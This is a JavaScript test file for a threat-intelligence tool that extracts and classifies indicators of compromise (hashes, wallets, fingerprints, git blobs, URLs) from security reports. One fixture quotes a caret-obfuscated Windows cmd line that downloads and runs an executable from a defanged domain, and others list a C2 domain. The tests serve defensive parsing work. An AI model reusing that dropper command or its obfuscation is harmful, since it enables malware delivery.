/**
 * Review queue 36141-36186 (tl-candidates-v79): defects found auditing the 41
 * Need Review reports against their publisher pages.
 *
 * A. 36142 / 36173: the TON raw wallet "0:2033…397b" in an attacker wallet
 *    table was typed as a SHA-256 file hash Indicator (tl-digest-v11).
 * B. 36150: the null checksum of a beacon request ("GET /payload?md5=000…0")
 *    was an MD5 Indicator.
 * C. 36141: "RDP Certificate SHA-256 (Cluster 2 - WorldStream): <v>" — the
 *    spaced dash inside the parenthetical cut the label to "WorldStream):", so
 *    the certificate fingerprint became a file hash.
 * D. 36174: git blob ids. A row label "Loader git blobs (skill forks)" kept the
 *    file reading because of "Loader"; a run "git blobs <h1> (17 repositories),
 *    <h2>, <h3> and <h4>" labelled only its head.
 * E. 36175 / 36177: HASSH SSH client fingerprints were MD5 file hashes.
 * F. 36162: a cmd caret-escaped curl URL ("h^tt^p^s:/^/bq^dr^zbyq[.]cn/
 *    Set^up^64[.]e^x^e") was read as the host "zbyq.cn" and the real URL lost
 *    (tl-defang-v10).
 * G. 36184: an "API key | <64 hex>" row in an explicit IOC table was correctly
 *    kept out of the hashes, but the completeness check counted it as a dropped
 *    row (explicit_table_rows_dropped, a finalize-blocking critical).
 */
import test from 'node:test';
import assert from 'node:assert/strict';
import { extractReportCandidates } from './extractionStages.js';
import { isReportIndicatorMember } from './indicatorMembership.js';
import { THREAT_LIBRARY_CANDIDATE_EXTRACTION_VERSION } from './candidateExtraction.js';
import { extractCanonicalDocumentFromHtml } from './extract/extractHtml.js';
import { classifyHexDigest, DIGEST_KINDS, isRawWorkchainAddress, wellKnownDigest } from './digestSemantics.js';
import { refangObservable, refangTextForExtraction, unescapeCmdCaretUrls } from './defang.js';

test('review queue 36141 contracts', () => {
  assert.equal(THREAT_LIBRARY_CANDIDATE_EXTRACTION_VERSION, 'tl-candidates-v79');
});

const URL = 'https://publisher.example/research';
function extractHtml(body) {
  const html = `<!doctype html><html lang="en"><head><title>Review queue 36141 fixture</title></head><body><article>
<h1>Synthetic campaign analysis</h1>
<p>Background paragraph describing how the operators staged their infrastructure.</p>
${body}
</article></body></html>`;
  const x = extractCanonicalDocumentFromHtml(html, { sourceUrl: URL, url: URL, finalUrl: URL, httpStatus: 200 });
  return extractReportCandidates({ source_type: 'url', source_url: URL }, x.document || x);
}
const byValue = (r, value) => r.candidates.find((c) => c.normalized_value === value) || null;
const isMember = (r, value) => {
  const c = byValue(r, value);
  return Boolean(c && isReportIndicatorMember(c));
};

const TON = '2033556a49942224b486e70fa8beeaeae4265dc4b10adffec2326c002d30397b';
const SAMPLE = '3f1d2a3c8e6b0a9f4c7d5e2b1a0f9e8d7c6b5a4f3e2d1c0b9a8f7e6d5c4b3a29';

test('A. a TON raw account address is a wallet id, never a SHA-256', () => {
  assert.equal(isRawWorkchainAddress(`0:${TON}`, TON), true);
  assert.equal(isRawWorkchainAddress(`wallet -1:${TON}`, TON), true);
  // An algorithm prefix or a longer number before the colon is not a workchain.
  assert.equal(isRawWorkchainAddress(`sha256:${TON}`, TON), false);
  assert.equal(isRawWorkchainAddress(`at 10:${TON}`, TON), false);
  assert.equal(classifyHexDigest(`Dogecoin ¶ 0:${TON} | TON`, TON).kind, DIGEST_KINDS.IDENTIFIER);

  const r = extractHtml(`<h2>Indicators of Compromise</h2>
<table><tr><th>Wallet Address</th><th>Network</th></tr>
<tr><td>0:${TON}</td><td>TON</td></tr></table>
<p>Dropper SHA-256: ${SAMPLE}</p>`);
  assert.equal(isMember(r, TON), false);
  assert.equal(byValue(r, TON)?.candidate_type, 'technical_artifact');
  assert.equal(isMember(r, SAMPLE), true);
});

test('B. an all-zero digest is a null checksum; other repeated digits stay hashes', () => {
  assert.ok(wellKnownDigest('0'.repeat(32)));
  assert.ok(wellKnownDigest('0'.repeat(64)));
  assert.equal(wellKnownDigest('a'.repeat(64)), null);
  const r = extractHtml(`<h2>Beacon</h2><pre>GET /payload?md5=${'0'.repeat(32)} HTTP/1.1</pre>
<h2>IOCs</h2><p>Dropper SHA-256: ${SAMPLE}</p>`);
  assert.equal(isMember(r, '0'.repeat(32)), false);
  assert.equal(isMember(r, SAMPLE), true);
});

test('C. a spaced dash inside an open parenthetical belongs to the label', () => {
  const v = '6641e154aeabb9bd9a19ac385a90233c177541635f8c1d873365f434c580d4aa';
  assert.equal(classifyHexDigest(`RDP Certificate SHA-256 (Cluster 2 - WorldStream): ${v}`, v).kind, DIGEST_KINDS.CERTIFICATE);
  // A dash outside parentheses still ends the label; a file noun keeps the file reading.
  assert.equal(classifyHexDigest(`Certificate notes - Loader SHA-256: ${v}`, v).kind, DIGEST_KINDS.FILE);
  assert.equal(classifyHexDigest(`Loader (sample - x64) SHA-256: ${v}`, v).kind, DIGEST_KINDS.FILE);
});

test('D. git blob rows and runs name repository objects', () => {
  const run = 'Other files | tools/README.txt git blobs 0dafca7ba5c0e28885bccb2b8a42762acd425200 (17 repositories), b0110ef132f0e18b53562740cdb7e46e3afa9e7a, d296a628d683c93ddfc1b5cfab2c373de3977b69 and 341109cc0872e03c43cd2635a648bbf5f5e23ef7 (first push)';
  for (const v of ['0dafca7ba5c0e28885bccb2b8a42762acd425200', 'b0110ef132f0e18b53562740cdb7e46e3afa9e7a', 'd296a628d683c93ddfc1b5cfab2c373de3977b69', '341109cc0872e03c43cd2635a648bbf5f5e23ef7']) {
    assert.equal(classifyHexDigest(run, v).kind, DIGEST_KINDS.OBJECT_ID, v);
  }
  const blob = '8ec1827cd7154d94db4fa4860bbc880bc44ed02d';
  const line = `Loader git blobs (skill forks) | 22eef2fe3dc2526fbe1911858cbe2c3c5e6289e4 agents-council, Jul 20 ${blob} yoinks`;
  assert.equal(classifyHexDigest(line, blob, { rowLabel: 'Loader git blobs (skill forks)' }).kind, DIGEST_KINDS.OBJECT_ID);
  // A file-noun row label without an object noun keeps the sample reading.
  assert.equal(classifyHexDigest(`Loader samples | ${blob}`, blob, { rowLabel: 'Loader samples' }).kind, DIGEST_KINDS.FILE);
  // "Git commit of the malware sample": the file noun after the object noun wins.
  assert.equal(classifyHexDigest(`x | ${blob}`, blob, { rowLabel: 'Git commit of the malware sample' }).kind, DIGEST_KINDS.FILE);

  const r = extractHtml(`<h2>Indicators of Compromise</h2>
<table><tr><th>Artifact</th><th>Value</th></tr>
<tr><td>Loader git blobs (skill forks)</td><td>22eef2fe3dc2526fbe1911858cbe2c3c5e6289e4 agents-council, Jul 20 ${blob} yoinks</td></tr>
<tr><td>Other files</td><td>${run.split(' | ')[1]}</td></tr></table>
<p>Dropper SHA-256: ${SAMPLE}</p>`);
  for (const v of ['22eef2fe3dc2526fbe1911858cbe2c3c5e6289e4', blob, 'b0110ef132f0e18b53562740cdb7e46e3afa9e7a', 'd296a628d683c93ddfc1b5cfab2c373de3977b69']) {
    assert.equal(isMember(r, v), false, v);
  }
  assert.equal(isMember(r, SAMPLE), true);
});

test('D. a git blob run in an explicit IOC table keeps its run label past neutral notes', () => {
  const run = 'tools/README.txt git blobs 0dafca7ba5c0e28885bccb2b8a42762acd425200 (17 repositories), b0110ef132f0e18b53562740cdb7e46e3afa9e7a and 341109cc0872e03c43cd2635a648bbf5f5e23ef7 (first push)';
  // The clean SHA-1 row makes "Value" an indicator column: the table is explicit.
  const r = extractHtml(`<h2>Indicators of Compromise</h2>
<table><tr><th>Artifact</th><th>Value</th></tr>
<tr><td>Other files</td><td>${run}</td></tr>
<tr><td>Loader SHA-1</td><td>9c4e1f7a2b8d3e6f0a1c5b7d9e2f4a6c8b0d1e3f</td></tr></table>`);
  for (const v of ['0dafca7ba5c0e28885bccb2b8a42762acd425200', 'b0110ef132f0e18b53562740cdb7e46e3afa9e7a', '341109cc0872e03c43cd2635a648bbf5f5e23ef7']) {
    assert.equal(isMember(r, v), false, v);
  }
  assert.equal(isMember(r, '9c4e1f7a2b8d3e6f0a1c5b7d9e2f4a6c8b0d1e3f'), true);
});

test('E. HASSH / HASSHServer are SSH handshake fingerprints', () => {
  const v = 'eeca2460550b9ded084ecf2f70a75356';
  assert.equal(classifyHexDigest(`${v} | HASSH | OpenSSH 10 hash`, v, { rowDescription: 'HASSH | OpenSSH 10 hash, this is common' }).kind, DIGEST_KINDS.CERTIFICATE);
  assert.equal(classifyHexDigest(`HASSHServer: ${v}`, v).kind, DIGEST_KINDS.CERTIFICATE);
  const r = extractHtml(`<h2>Indicators of Compromise</h2>
<table><tr><th>Value</th><th>Type</th><th>Notes</th></tr>
<tr><td>${v}</td><td>HASSH</td><td>OpenSSH 10 hash, this is common</td></tr></table>
<p>Dropper SHA-256: ${SAMPLE}</p>`);
  assert.equal(isMember(r, v), false);
  assert.equal(isMember(r, SAMPLE), true);
});

test('F. a cmd caret-escaped URL is read without its carets', () => {
  const cmd = '-o %public%\\501\\Se^tup^64.exe h^tt^p^s:/^/bq^dr^zbyq[.]cn/Set^up^64[.]e^x^e & %public%\\501\\Setup64.exe';
  assert.match(refangTextForExtraction(cmd), /https:\/\/bqdrzbyq\.cn\/Setup64\.exe &/);
  assert.equal(refangObservable('h^tt^p^s:/^/bq^dr^zbyq[.]cn/Set^up^64[.]e^x^e'), 'https://bqdrzbyq.cn/Setup64.exe');
  // Carets outside a caret-spelled scheme are untouched (regex anchors, paths).
  assert.equal(unescapeCmdCaretUrls('regex ^https?://a.b/^x and c^d'), 'regex ^https?://a.b/^x and c^d');
  assert.equal(unescapeCmdCaretUrls('see https://a.b/x^y'), 'see https://a.b/x^y');

  const r = extractHtml(`<h2>Dropper command line</h2><pre>md %public%\\501 &amp; ${cmd.replace(/&/g, '&amp;')}</pre>`);
  assert.ok(byValue(r, 'https://bqdrzbyq.cn/Setup64.exe'), 'caret URL extracted');
  assert.equal(byValue(r, 'zbyq.cn'), null);
});

test('G. a credential-labelled hex row is a deliberate exclusion, not a dropped row', () => {
  const key = '22967adc65980e8a5c0916b77f6197a97752189138289654e9c38cccea036c89';
  const r = extractHtml(`<h2>Indicators of Compromise</h2>
<table><tr><th>Type</th><th>Value</th><th>Notes</th></tr>
<tr><td>C2 domain</td><td>rlxms[.]com</td><td>C2 domain returned by the contract</td></tr>
<tr><td>API key</td><td>${key}</td><td>Sent in the X-API-Key header</td></tr>
<tr><td>SHA-256</td><td>${SAMPLE}</td><td>Dropper</td></tr></table>`);
  assert.equal(isMember(r, key), false);
  assert.equal(isMember(r, SAMPLE), true);
  assert.equal(isMember(r, 'rlxms.com'), true);
  const et = r.diagnostics.explicit_tables;
  assert.equal(et.inconsistent, false);
  assert.deepEqual(et.missing_identities, []);
  assert.ok(et.deliberately_excluded.includes(`sha256:${key}`));
  assert.ok(et.dropped_asserted_identities.some((d) => d.value === key && d.reason === 'credential_labeled_hex'));
  const codes = (r.diagnostics.quality?.warnings || []).map((w) => w.code);
  assert.ok(!codes.includes('explicit_table_rows_dropped'));
  assert.ok(!codes.includes('table_observable_not_extracted'));
});

test('G. control: a hash row that never materializes still blocks', async () => {
  const { createExplicitTableAssertionTracker } = await import('./explicitTableCompleteness.js');
  const t = createExplicitTableAssertionTracker();
  t.rememberAsserted('sha256', SAMPLE);
  t.rememberDropped('sha256', SAMPLE, 'rejected');
  const out = t.finalize([]);
  assert.equal(out.inconsistent, true);
  assert.deepEqual(out.missing_identities, [`sha256:${SAMPLE}`]);
});
